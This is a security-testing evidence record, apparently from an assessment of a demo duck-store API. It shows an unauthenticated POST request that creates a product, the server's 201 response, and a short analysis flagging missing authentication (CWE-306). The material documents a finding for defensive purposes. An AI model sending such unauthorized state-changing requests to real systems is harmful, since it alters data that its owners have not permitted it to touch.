## Evidence: unauth-product-create — Unauthenticated Product Creation

### Request
POST /api/v1/products/ HTTP/1.1
Host: duck-store.escape.tech
Content-Type: application/json

{"name":"unauth-prod","description":"x","price":1.0,"stock":1,"color":"red","material":"rubber","size":"S","image_url":"x"}

### Response
HTTP/1.1 201 Created
Content-Type: application/json

{"name":"unauth-prod","description":"x","price":1.0,"stock":1,"color":"red","material":"rubber","size":"S","image_url":"x","id":16}

### Analysis
The catalog creation endpoint accepts unauthenticated requests and returns 201 with a new product id, proving missing authentication on a state-changing endpoint (CWE-306).
